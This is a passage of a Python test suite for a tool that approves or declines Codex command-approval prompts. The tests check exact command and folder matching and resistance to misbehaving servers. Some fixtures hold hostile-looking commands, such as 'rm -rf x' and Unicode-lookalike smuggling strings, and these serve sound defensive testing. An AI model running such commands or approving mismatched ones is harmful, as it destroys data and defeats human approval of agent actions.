                ("HTTP/1.1 101 Switching Protocols\r\nconnection: Upgrade", False),
                ("HTTP/1.1 101 Switching Protocols\r\nx-note: sec-websocket-accept: " + proof, False),
                ("HTTP/1.1 101 Switching Protocols\r\nsec-websocket-accept: %sx" % proof, False),
                ("HTTP/1.1 101 Switching Protocols\r\nsec-websocket-accept: %s\r\nsec-websocket-accept: x"
                 % proof, False),
                ("", False)):
            self.assertIs(codex.accepts(head.encode("ascii"), key), expected, head)


class CodexRequestTests(unittest.TestCase):
    """Which request a click may answer, judged from the server's messages
    alone, without a connection."""

    def pick(self, *messages, **ask):
        heard = codex.Heard(dict({"thread": CODEX_THREAD, "call": "call_1", "command": "echo hi",
                                  "cwd": CODEX_FOLDER, "allow": True}, **ask))
        for message in messages:
            heard.note(json.loads(json.dumps(message)))
        try:
            return heard.pick("accept").number
        except codex.Stop as stop:
            return stop.reason

    def test_only_a_request_that_was_settled_is_gone(self):
        # By now the server has said that the session waits. So when nothing
        # fits, something waits all the same, and only the request itself,
        # come and then settled, says that it is over.
        other = codex_asks(8, itemId="call_2", command="/bin/zsh -lc 'echo two'")
        for call in ("call_1", None):
            for heard in ((), (codex_resolved(),), (other,), (other, codex_resolved(8))):
                self.assertEqual(self.pick(*heard, call=call), "unmatched", heard)
            for heard in ((codex_asks(), codex_resolved()), (codex_asks(), other, codex_resolved())):
                self.assertEqual(self.pick(*heard, call=call), "gone", heard)

    def test_a_different_command_is_not_picked(self):
        for pair in (("echo hi ", "echo hi"), ("echo hi", "echo  hi"), ("echo hi", "echo HI"), ("", "echo hi"),
                     ("echo caf\u00e9", "echo cafe\u0301"), ("rm a\u037e touch b", "rm a; touch b"),
                     ("echo \u212a", "echo K"), ("echo \u1fefid\u1fef", "echo `id`"),
                     ("echo one\r\necho two", "echo one\necho two"), ("echo a\u200bb", "echo ab")):
            for shown, asked in (pair, pair[::-1]):
                message = codex_asks(command="/bin/zsh -lc '%s'" % asked)
                self.assertEqual(self.pick(message, command=shown), "different", pair)
                self.assertEqual(self.pick(message, call=None, command=shown), "unmatched", pair)
                self.assertEqual(self.pick(message, command=asked), 7, pair)
                self.assertEqual(self.pick(message, call=None, command=asked), 7, pair)

    def test_a_different_folder_is_not_picked(self):
        # The last ones are no path on either side. Two missing folders do
        # not agree about where a command runs.
        for pair in (("/work", "/work/project"), ("/work/project/sub", "/work/project"),
                     ("/work/./project", "/work/project"), ("/work/other/../project", "/work/project"),
                     ("/Work/project", "/work/project"), ("/", "/work"), ("/work/caf\u00e9", "/work/cafe\u0301"),
                     ("work/project", "/work/project"), ("", "/work/project"), ("project", "project"),
                     ("", ""), ("", "/")):
            for shown, asked in (pair, pair[::-1]):
                self.assertEqual(self.pick(codex_asks(cwd=asked), cwd=shown), "different", pair)
                self.assertEqual(self.pick(codex_asks(cwd=asked), call=None, cwd=shown), "unmatched", pair)

    def test_a_slash_at_the_end_is_no_other_folder(self):
        # Codex keeps the slash a workdir ends in. It is the same folder with
        # or without one, wherever a link of that name leads.
        for shown, asked in (("/work/project", "/work/project/"), ("/work/project//", "/work/project"), ("/", "/")):
            self.assertEqual(self.pick(codex_asks(cwd=asked), cwd=shown), 7)
            self.assertEqual(self.pick(codex_asks(cwd=asked), call=None, cwd=shown), 7)

    def test_an_odd_value_in_any_field_ends_it(self):
        # Every field either says one plain command or ends it, whatever odd
        # value it holds. The ones that may be odd say nothing of what runs.
        odd = [None, ABSENT, 0, 1, True, False, [], {}, [None], "", "x", ["command"], {"kind": "command"}]
        nothing, anything = 2, len(odd)     # the first two say that there is nothing
        fields = dict.fromkeys(("kind", "threadId", "turnId", "itemId", "command", "cwd", "environmentId",
                                "availableDecisions"), 0)
        fields.update(dict.fromkeys(("approvalId", "networkApprovalContext", "additionalPermissions",
                                     "proposedNetworkPolicyAmendments"), nothing))
        fields.update(dict.fromkeys(("startedAtMs", "reason", "commandActions",
                                     "proposedExecpolicyAmendment"), anything))
        self.assertEqual(set(fields), set(codex.KNOWN))
        for call in ("call_1", None):
            for field, allowed in fields.items():
                for index, value in enumerate(odd):
                    # A name is a name: these two may be any text at all.
                    if isinstance(value, str) and (field == "turnId" or field == "itemId" and call is None):
                        continue
                    picked = self.pick(codex_asks(**{field: value}), call=call)
                    self.assertEqual(picked == 7, index < allowed, (call, field, value, picked))
            self.assertNotEqual(self.pick(codex_asks(brandNew=None), call=call), 7)

    def test_a_number_that_is_none_is_not_picked(self):
        for number in ("7", True, False, 7.5, 7.0, 1 << 63, -(1 << 63) - 1, 1e30, [7], {}):
            self.assertEqual(self.pick(codex_asks(number)), "unclear", number)
        for number in (0, -3, (1 << 63) - 1, -(1 << 63)):
            self.assertEqual(self.pick(codex_asks(number)), number)

    def test_params_that_are_no_object_are_heard_as_none(self):
        for params in (None, [], "x", 7):
            for method in ("item/completed", "turn/completed", "serverRequest/resolved", "x"):
                self.assertEqual(self.pick({"method": method, "params": params}, codex_asks()), 7)
        for params in ({"item": None}, {"item": {"id": 7}}, {"item": {"id": "call_1", "status": []}},
                       {"turn": 7}, {"turn": {"id": CODEX_TURN, "status": {}}}, {"requestId": [7]}):
            for method in ("item/completed", "turn/completed", "serverRequest/resolved"):
                self.assertEqual(self.pick(codex_asks(), {"method": method, "params": dict(
                    params, threadId=CODEX_THREAD)}), 7, (method, params))


class CodexExchangeTests(unittest.TestCase):
    """One answer, against every kind of server, over a real socket. In every
    case an answer reaches the server exactly when the word for how it ended
    says that one may have, and the client has closed its end."""

    def ask(self, layout, **changes):
        return dict({"codex_home": layout.codex_home, "thread": CODEX_THREAD, "call": "call_1",
                     "command": "echo hi", "cwd": CODEX_FOLDER, "allow": True}, **changes)

    def exchange(self, server, limits=PATIENT, **ask):
        """The word one exchange with `server` ends in. Whether it said that
        an answer was going out must agree with it, too."""
        said = []
        word = codex.exchange(self.ask(server.layout, **ask), lambda: said.append(1), server.layout.base, limits)
        self.assertEqual(len(said), word == "answered" or helper.CODEX_REASONS[word] == "unconfirmed", word)
        return word

    def check(self, name, expected, allow=True, limits=PATIENT, script=None, **play):
        with self.subTest(name):
            server = FakeCodex(script or (lambda visitor: visitor.serve(**play)))
            began = time.monotonic()
            try:
                word = self.exchange(server, limits, allow=allow)
                took = time.monotonic() - began
            finally:
                server.finish()
            self.assertEqual(word, expected)
            sent = word == "answered" or helper.CODEX_REASONS[word] == "unconfirmed"
            self.assertEqual(server.answers, [codex_answered("accept" if allow else "cancel")] if sent else [])
            self.assertTrue(server.left or "breaks off" in name or name == "closes at once")
            self.assertLess(took, 20)

    def test_a_server_that_does_not_speak_as_it_should(self):
        def after_hello(*data):
            def script(visitor):
                visitor.upgrade()
                visitor.read()
                visitor.write(b"".join(data))
            return script

        def flood(data):
            def script(visitor):
                visitor.upgrade()
                while True:
                    visitor.write(data)
            return script
        self.check("closes at once", "closed", script=lambda visitor: visitor.hang_up())
        self.check("never answers the handshake", "slow", limits=SHORT, script=lambda visitor: None)
        self.check("answers with a web page", "unclear", script=lambda visitor: visitor.write(
            b"HTTP/1.1 200 OK\r\n\r\nhi"))
        self.check("sends a header without end", "unclear", script=lambda visitor: visitor.write(
            b"HTTP/1.1 101 " + b"a" * 40000))
        self.check("does not prove that it means a WebSocket", "unclear", proof=b"s3pPLMBiTxaQ9kYGzzhZRbK+xOo=")
        self.check("says nothing after the handshake", "slow", limits=SHORT,
                   script=lambda visitor: visitor.upgrade())
        self.check("announces a message of a terabyte", "unclear",
                   script=after_hello(b"\x81\x7f" + (1 << 40).to_bytes(8, "big")))
        self.check("floods", "unclear", script=flood(server_frame(1, json.dumps(
            {"method": "x", "params": {"pad": "z" * 60000}}).encode("ascii"))))
        self.check("floods with small notices", "slow", limits=SHORT,
                   script=flood(server_frame(1, b'{"method":"x"}') * 100))
        self.check("floods with pongs", "slow", limits=SHORT, script=flood(server_frame(10, b"") * 1000))
        self.check("sends pings and never reads the pongs", "slow", limits=SHORT,
                   script=flood(server_frame(9, b"a" * 125)))
        self.check("sends a masked frame", "unclear", script=after_hello(server_frame(1, b"{}", masked=True)))
        self.check("sends text that is not JSON", "unclear", script=after_hello(server_frame(1, b"nope")))
        self.check("sends JSON that is no object", "unclear", script=after_hello(server_frame(1, b"[1]")))
        self.check("sends text that is not UTF-8", "unclear", script=after_hello(
            server_frame(1, b'{"method":"\xff"}')))
        self.check("sends JSON nested without end", "unclear", script=after_hello(
            server_frame(1, b"[" * (2 << 20))))
        self.check("says goodbye instead of hello", "closed", script=after_hello(server_frame(8, b"\x03\xe8")))
        self.check("does not take the greeting", "unclear", script=lambda visitor: (
            visitor.upgrade(), visitor.send(dict(codex_error("no"), id=visitor.read()["id"]))))
        self.check("belongs to another home", "misplaced", home="/private/tmp")
        self.check("names no home", "misplaced", script=lambda visitor: (
            visitor.upgrade(), visitor.send({"id": visitor.read()["id"], "result": {}})))

    def test_a_number_too_long_to_read_ends_it(self):
        # Turning one into an int takes quadratic time before python 3.11.
        # Wherever it stands, the message is not one that was understood.
        digits = b"1" * 300000
        for text in (b'{"id":1,"result":' + digits + b"}", b'{"method":"x","params":{"a":[-' + digits + b"]}}"):
            self.check("sends %s..." % text[:20], "unclear", script=lambda visitor: (
                visitor.upgrade(), visitor.read(), visitor.write(server_frame(1, text))))
        # After the answer it is no reason to say that nothing was sent.
        self.check("sends it once it has been answered", "unconfirmed", answered=lambda visitor: visitor.write(
            server_frame(1, b'{"method":"x","params":' + digits + b"}")))

    def test_what_the_server_says_about_the_session(self):
        active = {"type": "active", "activeFlags": ["waitingOnApproval"]}
        self.check("the session is another process's", "not_loaded", reads=[codex_session({"type": "notLoaded"})])
        self.check("the server never heard of the session", "not_loaded",
                   reads=[codex_error("thread not loaded: " + CODEX_THREAD)])
        self.check("the server cannot say", "unclear",
                   reads=[codex_error("failed to read thread: disk I/O error", code=-32603)])
        self.check("another session is not loaded", "unclear",
                   reads=[codex_error("thread not loaded: " + CODEX_OTHER_THREAD)])
        self.check("it tells of another session", "unclear", reads=[codex_session(active, id=CODEX_OTHER_THREAD)])
        self.check("it names no status", "unclear", reads=[codex_session(None)])
        self.check("a status nobody knows", "unclear", reads=[codex_session(dict(active, type="paused"))])
        self.check("the turn is over", "not_waiting", reads=[CODEX_IDLE])
        self.check("the session broke", "not_waiting", reads=[codex_session({"type": "systemError"})])
        self.check("the turn goes on and asks nothing", "not_waiting",
                   reads=[codex_session({"type": "active", "activeFlags": []})])
        self.check("a session waiting on a question, not an approval", "not_waiting",
                   reads=[codex_session({"type": "active", "activeFlags": ["waitingOnUserInput"]})])
        # Codex may still wait, so none of these may be called over.
        self.check("the turn goes on and what it waits on is not said", "unclear",
                   reads=[codex_session({"type": "active"})])
        self.check("what it waits on is no list", "unclear",
                   reads=[codex_session({"type": "active", "activeFlags": "waitingOnApproval"})])
        self.check("it waits on something nobody knows", "unclear", reads=[codex_session(
            {"type": "active", "activeFlags": ["waitingOnUserInput", "waitingOnReview"]})])
        self.check("it waits on something nobody knows after joining", "unclear", reads=[
            CODEX_WAITING, codex_session({"type": "active", "activeFlags": ["waitingOnReview"]})])
        self.check("a subagent's session", "subagent",
                   reads=[codex_session(active, parentThreadId=CODEX_OTHER_THREAD)])
        self.check("the server is restarting", "restarting", resume=codex_error(
            "Server is draining; retry after reconnecting", data={"reason": "serverShuttingDown"}))
        self.check("the session cannot be joined", "unclear", resume=codex_error("already has an active writer"))
        self.check("the prompt was answered while joining", "not_waiting", reads=[CODEX_WAITING, CODEX_IDLE])
        self.check("the session was unloaded while joining", "not_waiting",
                   reads=[CODEX_WAITING, codex_session({"type": "notLoaded"})])

    def test_a_session_that_does_not_wait_is_never_joined(self):
        # Joining any other can load it, or set its queued work going.
        for read in (codex_session({"type": "notLoaded"}), CODEX_IDLE, codex_error("no"),
                     codex_session({"type": "active", "activeFlags": []})):
            server = FakeCodex(lambda visitor: visitor.serve(reads=[read]))
            self.exchange(server)
            self.assertNotIn("thread/resume", "".join(server.finish().messages))

    def test_the_request_is_given_the_time_to_come(self):
        # It comes by itself, a while after the session is joined. Until it
        # has, the server is not asked again whether the session waits.
        early = []

        def later(visitor):
            early.extend(select.select([visitor.sock], [], [], 0.2)[0])
            visitor.send(codex_asks())
        server = FakeCodex(lambda visitor: visitor.serve(asks=[], resumed=later))
        self.assertEqual(self.exchange(server), "answered")
        server.finish()
        self.assertEqual(early, [])

    def test_requests_that_are_not_one_yes_or_no_to_the_command_shown(self):
        def asked(name, expected, allow=True, limits=PATIENT, **changes):
            self.check(name, expected, allow, limits, asks=[codex_asks(**changes)])
        asked("a field nobody has seen before", "unknown", alsoDeletes=["/"])
        asked("network access", "network", networkApprovalContext={"host": "x", "protocol": "https"},
              command=ABSENT, cwd=ABSENT)
        asked("network access beside the command", "network", proposedNetworkPolicyAmendments=[])
        asked("extra permissions", "permissions", additionalPermissions={"network": {"enabled": True}})
        asked("another environment", "environment", environmentId="cloud-1")
        asked("no environment named", "environment", environmentId=None)
        asked("a retry of the same command", "anything", approvalId="again")
        asked("a human-only checkpoint", "anything", kind="humanCommand")
        asked("a kind it does not say", "anything", kind=ABSENT)
        asked("input to the terminal this command opened", "input", kind="writeStdin", approvalId="call_2",
              command="write_stdin --session-id 51425 'confirm\n'")
        asked("an edit under the same id", "anything", method="item/fileChange/requestApproval")
        asked("a shell this program does not know", "unreadable", command="/usr/bin/python3 -c 'echo hi'")
        asked("a program called bash in the project", "unreadable", command="/work/project/bash -lc 'echo hi'")
        asked("an extra word after the command", "unreadable", command="/bin/zsh -lc 'echo hi' rm")
        asked("a command that is no text", "unreadable", command=["/bin/zsh", "-lc", "echo hi"])
        asked("another command", "different", command="/bin/zsh -lc 'echo hi; echo ho'")
        asked("another folder", "different", cwd="/work")
        asked("a number that is none", "unclear", number="7")
        asked("accept is not on offer", "not_offered", availableDecisions=["cancel"])
        asked("cancel is not on offer", "not_offered", allow=False, availableDecisions=["accept", "decline"])
        asked("nothing is said to be on offer", "not_offered", availableDecisions=ABSENT)
        asked("accept only in another shape", "not_offered",
              availableDecisions=[{"accept": True}, "acceptForSession", "cancel"])
        asked("only another session's request comes", "unmatched", limits=BRIEF, threadId=CODEX_OTHER_THREAD)
        asked("only another request comes", "unmatched", limits=BRIEF, itemId="call_2")
        # The real server keeps a human-only checkpoint from a client that did
        # not ask for those, and says nothing about keeping it.
        self.check("the request never comes", "unmatched", limits=BRIEF, asks=[])
        self.check("the same item id twice", "several", asks=[codex_asks(), codex_asks(8)])
        self.check("the request was settled before we could answer", "gone",
                   asks=[codex_asks(), codex_resolved()])
        self.check("one number for two requests", "unclear", asks=[
            codex_asks(itemId="call_2", command="/bin/zsh -lc 'rm -rf x'"), codex_asks()])

    def test_what_becomes_of_an_answer_that_was_sent(self):
        def then(*messages, **more):
            """The server says these once it has the answer, and hangs up
            with `leaves`."""
            def answered(visitor):
                if messages:
                    visitor.send(*messages)
                if more.get("leaves"):
                    visitor.hang_up()
            return answered
        done = codex_resolved()
        self.check("a normal answer", "answered")
        self.check("the command fails", "answered", answered=then(done, codex_ended("failed", 1)))
        # Approved, and stopped by the person's ESC at the same moment. The
        # real server says the same whether the command had started or not.
        # Another client's reply that Codex cannot read ends this way too.
        self.check("the command is stopped", "stopped", answered=then(done, codex_ended("failed", None)))
        self.check("we say no, and the command is stopped", "unconfirmed", allow=False,
                   answered=then(done, codex_ended("failed", None)))
        self.check("the command is still running", "answered", limits=RUNNING, answered=then(done))
        self.check("never confirms the answer", "unconfirmed", limits=BRIEF, answered=then())
        self.check("confirms another request", "unconfirmed", limits=BRIEF, answered=then(
            codex_resolved(8), codex_resolved("7"), codex_resolved(7.0), codex_ended("completed")))
        self.check("breaks off right after our answer", "unconfirmed", answered=then(leaves=True))
        self.check("confirms, then breaks off", "unconfirmed", answered=then(done, leaves=True))
        self.check("answers our answer with nonsense", "unconfirmed",
                   answered=lambda visitor: visitor.write(server_frame(1, b"nope")))
        self.check("somebody else said no first", "overtaken", answered=then(done, codex_ended("declined", None)))
        self.check("we say no, somebody else had said yes", "overtaken", allow=False,
                   answered=then(done, codex_ended("completed")))
        self.check("the same, and the command is still running", "unconfirmed", allow=False, limits=BRIEF,
                   answered=then(done))
        self.check("we say no and it counts", "answered", allow=False,
                   answered=then(done, codex_ended("declined", None)))
        self.check("we say no to an older server", "answered", allow=False,
                   answered=then(done, codex_turn_ended("interrupted")))
        # All an older server says when somebody else had said no. But an ESC
        # right after our yes looks the same on every one, and there the
        # command goes on running.
        self.check("we say yes, and only the turn is said to be cut short", "unconfirmed",
                   answered=then(done, codex_turn_ended("interrupted")))
        self.check("the turn ends without a word about the command", "unconfirmed",
                   answered=then(done, codex_turn_ended("completed")))
        self.check("an end nobody knows", "unconfirmed", answered=then(done, codex_ended("parked")))
        self.check("another session's turn ends", "answered", limits=RUNNING,
                   answered=then(done, codex_turn_ended("interrupted", CODEX_OTHER_THREAD)))
        self.check("news of other commands says nothing about ours", "answered", answered=then(
            done, codex_ended("declined", None, item="call_2"),
            codex_ended("declined", None, thread=CODEX_OTHER_THREAD), codex_ended("completed")))

    def test_it_asks_only_what_one_answer_needs(self):
        # The whole of what a server hears, in order, and nothing beside it.
        # No override, no turn asked for, no capability that would have it
        # send human-only checkpoints.
        server = FakeCodex()
        self.assertEqual(self.exchange(server), "answered")
        server.finish()
        self.assertEqual(server.goodbyes, 1)
        thread = '"threadId":"%s"' % CODEX_THREAD
        self.assertEqual(server.messages[1:], [
            '{"method":"initialized"}',
            '{"id":2,"method":"thread/read","params":{%s}}' % thread,
            '{"id":3,"method":"thread/resume","params":{"excludeTurns":true,%s}}' % thread,
            '{"id":4,"method":"thread/read","params":{%s}}' % thread,
            codex_answered()])
        self.assertEqual(json.loads(server.messages[0]), {"id": 1, "method": "initialize", "params": {
            "clientInfo": codex.CLIENT,
            "capabilities": {"experimentalApi": True, "optOutNotificationMethods": codex.UNNEEDED}}})

    def test_the_server_does_not_take_on_our_name(self):
        # It adopts the name of whoever connects for every session it runs,
        # unless it is one of the two it reserves.
        self.assertEqual(codex.CLIENT["name"], "codex_app_server_daemon")
        self.assertEqual(codex.CLIENT["title"], "SwarmBar")
        self.assertIn("version", codex.CLIENT)
        # What the outcome rests on must not be among what is turned off.
        self.assertFalse({"serverRequest/resolved", "item/completed", "turn/completed"} & set(codex.UNNEEDED))

    def test_no_other_request_is_ever_replied_to(self):
        # Any reply counts as an answer on the real server, an error for a
        # method the client does not know included, and it sends requests to
        # clients that asked for none. All but the one are left alone.
        strangers = [
            codex_asks(1, threadId=CODEX_OTHER_THREAD, itemId="call_9"),
            codex_asks(2, itemId="call_2", command="/bin/zsh -lc 'rm -rf x'"),
            codex_asks(3, "item/fileChange/requestApproval", itemId="call_3"),
            codex_asks(4, "item/permissions/requestApproval", itemId="call_4"),
            codex_asks(5, "item/tool/requestUserInput", itemId="call_5"),
            codex_asks(6, "mcpServer/elicitation/request", itemId="call_6"),
            {"method": "no/such/method", "id": 9},
            {"method": "no/such/method", "id": "text", "params": {"threadId": CODEX_THREAD}},
            {"method": "execCommandApproval", "id": 10, "params": None}]
        server = FakeCodex(lambda visitor: visitor.serve(
            before_hello=lambda each: each.send(*strangers), late=[{"method": "no/such/method", "id": 11}],
            answered=lambda each: (each.send({"method": "no/such/method", "id": 12}, codex_resolved()),
                                   each.send({"method": "no/such/method", "id": 13}, codex_ended("completed")))))
        self.assertEqual(self.exchange(server), "answered")
        self.assertEqual(server.finish().answers, [codex_answered()])

    def test_pings_are_paid_back(self):
        # Pings and a message in three pieces are ordinary traffic.
        text = json.dumps({"method": "note", "params": {"a": "b" * 300}}).encode("ascii")

        def chatter(visitor):
            visitor.write(server_frame(9, b"hello"))
            visitor.write(server_frame(1, text[:10], last=False) + server_frame(9, b"mid")
                          + server_frame(0, text[10:200], last=False) + server_frame(0, text[200:]))
        server = FakeCodex(lambda visitor: visitor.serve(before_hello=chatter))
        self.assertEqual(self.exchange(server), "answered")
        self.assertEqual(server.finish().pongs, 2)

    def test_the_same_characters_are_answered(self):
        # An odd command and folder that are the same are answered.
        for command in ("echo caf\u00e9 cafe\u0301", "cat <<'EOF'\nfirst\r\n\ttabbed\n\nEOF",
                        "printf '%s' \"it's\" \\\\ `true` # note", "   ", "", "echo \U0001f680 \u202eabc"):
            line, folder = "/bin/zsh -lc '%s'" % command.replace("'", "'\"'\"'"), '/work/\u6f22 "odd"'
            server = FakeCodex(lambda visitor: visitor.serve(asks=[codex_asks(command=line, cwd=folder)]))
            self.assertEqual(self.exchange(server, command=command, cwd=folder), "answered", command)
            self.assertEqual(len(server.finish().answers), 1)

    TWO = [codex_asks(0), codex_asks(1, itemId="call_2", command="/bin/zsh -lc 'echo two'")]

    def test_the_rows_own_request_is_answered(self):
        # Two prompts wait and the row's is answered, whichever is in front.
        def play(visitor):
            visitor.serve(asks=self.TWO, answered=lambda each: each.send(
                codex_resolved(1), codex_ended("completed", item="call_2")))
        server = FakeCodex(play)
        self.assertEqual(self.exchange(server, call="call_2", command="echo two"), "answered")
        self.assertEqual(server.finish().answers, [codex_answered(number=1)])
        # The first one's id with the second one's text is neither.
        server = FakeCodex(play)
        self.assertEqual(self.exchange(server, command="echo two"), "different")
        self.assertEqual(server.finish().answers, [])

    def test_code_mode_is_matched_by_its_command(self):
        # In code mode the server names the item itself, so the row has no id
        # for it and the command and folder must single one out.
        server = FakeCodex(lambda visitor: visitor.serve(
            asks=[codex_asks(0, itemId="exec-1", command="/bin/zsh -lc 'echo one'"),
                  codex_asks(1, itemId="exec-2", command="/bin/zsh -lc 'echo two'")],
            answered=lambda each: each.send(codex_resolved(1), codex_ended("completed", item="exec-2"))))
        self.assertEqual(self.exchange(server, call=None, command="echo two"), "answered")
        self.assertEqual(server.finish().answers, [codex_answered(number=1)])

    def test_two_alike_in_code_mode_are_neither_answered(self):
        # The server hands waiting requests over one at a time, and its reply
        # to a later question can overtake the second. So a twin that comes
        # after that reply still counts.
        twin = codex_asks(8, itemId="exec-2")
        more = codex_asks(8, itemId="exec-2", additionalPermissions={"network": {"enabled": True}})
        for asks, late in (([twin], []), ([], [twin]), ([more], []), ([], [self.TWO[1], more])):
            server = FakeCodex(lambda visitor: visitor.serve(asks=[codex_asks(itemId="exec-1")] + asks, late=late))
            self.assertEqual(self.exchange(server, call=None), "several")
            self.assertEqual(server.finish().answers, [])
        # One of the two settled in the meantime leaves one.
        server = FakeCodex(lambda visitor: visitor.serve(
            asks=[twin, codex_asks(itemId="exec-1"), codex_resolved(8)],
            answered=lambda each: each.send(codex_resolved(), codex_ended("completed", item="exec-1"))))
        self.assertEqual(self.exchange(server, call=None), "answered")
        self.assertEqual(server.finish().answers, [codex_answered()])

    def test_in_code_mode_what_does_not_fit_may_be_the_rows_own(self):
        # Without an id the row's own request can look like another: its login
        # shell is no system one, its folder is spelled another way, its
        # command is not told. Codex still waits, so the person is sent to the
        # terminal and not told that it is over.
        for changes in ({"command": "/opt/tools/bin/bash -lc 'echo hi'"}, {"cwd": "/work/./project"},
                        {"command": "<command included NUL byte>"},
                        {"networkApprovalContext": {"host": "x", "protocol": "https"}, "command": ABSENT,
                         "cwd": ABSENT}):
            server = FakeCodex(lambda visitor: visitor.serve(asks=[codex_asks(itemId="exec-1", **changes)]))
            self.assertEqual(self.exchange(server, BRIEF, call=None), "unmatched", changes)
            self.assertEqual(server.finish().answers, [])

    def test_code_mode_still_asks_for_nothing_more(self):
        server = FakeCodex(lambda visitor: visitor.serve(asks=[
            codex_asks(itemId="exec-1", additionalPermissions={"network": {"enabled": True}})]))
        self.assertEqual(self.exchange(server, call=None), "permissions")
        self.assertEqual(server.finish().answers, [])

    def test_a_requests_number_goes_back_exactly(self):
        # It is one counter for every session of the server, so it goes back
        # exactly as it came or not at all.
        for number in (0, -3, 9007199254740993, (1 << 63) - 1):
            server = FakeCodex(lambda visitor: visitor.serve(
                asks=[codex_asks(number)],
                answered=lambda each: each.send(codex_resolved(number), codex_ended("completed"))))
            self.assertEqual(self.exchange(server), "answered")
            self.assertEqual(server.finish().answers, [codex_answered(number=number)])

    def test_nothing_is_answered_that_nobody_would_hear_of(self):
        # Whoever asked for the exchange is gone when it cannot be told that
        # an answer is about to go out. So none does.
        server = FakeCodex()

        def gone():
            raise BrokenPipeError(32, "Broken pipe")
        with self.assertRaises(BrokenPipeError):
            codex.exchange(self.ask(server.layout), gone, server.layout.base, PATIENT)
        server.finish()
        self.assertEqual(server.answers, [])
        self.assertTrue(server.left)

    def test_a_server_may_stop_at_any_byte(self):
        # A server that goes quiet, or away, after any byte it sends. What
        # was sent decides the outcome, and the time limit holds.
        import concurrent.futures
        whole = FakeCodex()
        self.assertEqual(self.exchange(whole), "answered")
        total = whole.finish().sent
        self.assertGreater(total, 500)

        def one(point, hangs_up):
            def script(visitor):
                visitor.budget, visitor.hangs_up_when_spent = point, hangs_up
                visitor.serve()
            server = FakeCodex(script)
            began = time.monotonic()
            word = self.exchange(server, SHORT)
            took = time.monotonic() - began
            answers = len(server.finish().answers)
            sent = word == "answered" or helper.CODEX_REASONS[word] == "unconfirmed"
            if answers != sent or word in ("no_server", "not_loaded") or took > 5:
                return "byte %d: %s, %d answers, %.1f s" % (point, word, answers, took)
        points = list(range(0, total, 23)) + [total - 1]
        with concurrent.futures.ThreadPoolExecutor(16) as pool:
            for hangs_up in (False, True):
                wrong = pool.map(lambda point: one(point, hangs_up), points)
                self.assertEqual([each for each in wrong if each], [])

    def test_a_trickle_is_cut_off(self):
        # Bytes that keep coming one by one do not stretch the time either.
        def trickle(visitor):
            visitor.upgrade()
            visitor.read()
            for byte in server_frame(1, b'{"method":"x","params":"' + b"z" * 60000 + b'"}'):
                visitor.write(bytes([byte]))
                time.sleep(0.001)
        server = FakeCodex(trickle)
        began = time.monotonic()
        self.assertEqual(self.exchange(server, SHORT), "slow")
        self.assertLess(time.monotonic() - began, 5)
        self.assertTrue(server.finish().left)

    def test_it_takes_seconds_not_minutes(self):
        limits = codex.Limits
        self.assertLessEqual(limits.seconds, 6)
        self.assertLessEqual(limits.appear + limits.settle + limits.confirm * 2, limits.seconds)
        self.assertLessEqual(limits.bytes, 8 << 20)
        self.assertLessEqual(limits.message, limits.bytes)
        # And whoever waits for it waits a little longer than that, not less.
        self.assertGreater(helper.CODEX_SECONDS, limits.seconds)
        self.assertLessEqual(helper.CODEX_SECONDS, limits.seconds + 3)

    # Finding the server.

    def found(self, layout, base=None, **ask):
        """What comes of looking for the server of `layout`, where no one
        listens."""
        return codex.exchange(self.ask(layout, **ask), lambda: self.fail("answered"), base or layout.base, SHORT)

    def laid_out(self, **how):
        layout = CodexLayout(**how)
        self.addCleanup(layout.remove)
        return layout

    def test_a_home_without_a_server_is_not_served(self):
        # Nothing there means no server holds the session: the link of one
        # whose process is gone, then without its socket, its folder, and on.
        layout = self.laid_out()
        layout.listen().close()
        self.assertEqual(self.found(layout), "no_server")
        for gone in (layout.socket, layout.folder, layout.link, layout.control, layout.codex_home, layout.home):
            (os.unlink if gone in (layout.socket, layout.link) else os.rmdir)(gone)
            self.assertEqual(self.found(layout), "no_server", gone)
        # While its folder is empty it does not matter how open that is.
        layout = self.laid_out()
        os.chmod(layout.folder, 0o755)
        self.assertEqual(self.found(layout), "no_server")
        # A socket in the home itself outlives its server, and the host's next
        # start, and Codex clears it away only to start another. A person may
        # have opened the folder up since.
        layout = self.laid_out(older=True)
        layout.listen().close()
        self.assertEqual(self.found(layout), "no_server")
        os.chmod(layout.control, 0o755)
        self.assertEqual(self.found(layout), "no_server")

    # The name of some other home's socket.
    NAME = "0a" * 32

    def test_a_leftover_link_to_nothing_is_no_server(self):
        # A server that is killed leaves its link behind. In a home that was
        # moved since, or copied from another user or host, it is not the link
        # Codex would make, and Codex starts no server over it. The sessions
        # run in their terminals from then on, and to refuse here would keep
        # every answer from them for good.
        for uid in (os.geteuid(), os.geteuid() + 1):
            layout = self.laid_out()
            # As /tmp is a link on macOS, and is none on Linux.
            alias = layout.base + "/alias"
            os.symlink(layout.base, alias)
            layout.relink("%s/codex-daemon-%d/%s" % (layout.base, uid, self.NAME))
            for base in (layout.base, alias):
                self.assertEqual(self.found(layout, base), "no_server", (base, uid))
            # A host that was restarted since has no folder either.
            os.rmdir(layout.folder)
            self.assertEqual(self.found(layout, alias), "no_server", uid)
        # As a Mac and a Linux host write it, for a user that is nobody here.
        # A home copied from the one to the other brings the other's name.
        layout = self.laid_out()
        for root in ("/private/tmp", "/tmp"):
            layout.relink("%s/codex-daemon-4000000000/%s" % (root, self.NAME))
            self.assertEqual(self.found(layout), "no_server", root)

    def test_a_link_that_does_not_fit_is_refused_unless_it_leads_to_nothing(self):
        # With anything at its end there may be a server yet, and for a socket
        # only connecting would tell, to a server that may be another home's.
        # An end where Codex puts no socket is not even looked at: a path that
        # somebody else chose can hang.
        mine, other, name = "codex-daemon-%d" % os.geteuid(), "codex-daemon-%d" % (os.geteuid() + 1), self.NAME
        for what, end, change in (
                ("a socket nobody listens on any more", mine + "/" + name,
                 lambda layout: layout.listen(layout.folder + "/" + name).close()),
                ("a file", mine + "/" + name, lambda layout: open(layout.folder + "/" + name, "w").close()),
                ("a folder that is a link", other + "/" + name,
                 lambda layout: os.symlink(layout.folder, layout.base + "/" + other)),
                ("a folder that is none of Codex's", "elsewhere/" + name, None),
                ("a folder of nobody's", "codex-daemon-me/" + name, None),
                ("a name Codex does not give", mine + "/app-server.sock", None),
                ("a name too long", mine + "/" + name + "0", None),
                ("a folder further down", mine + "/" + other + "/" + name, None)):
            layout = self.laid_out()
            layout.relink(layout.base + "/" + end)
            if change:
                change(layout)
            self.assertEqual(self.found(layout), "misplaced", what)
        layout = self.laid_out()
        for end in ("../../../%s/%s" % (mine, name), "/nowhere/%s/%s" % (mine, name), "/", "x"):
            layout.relink(end)
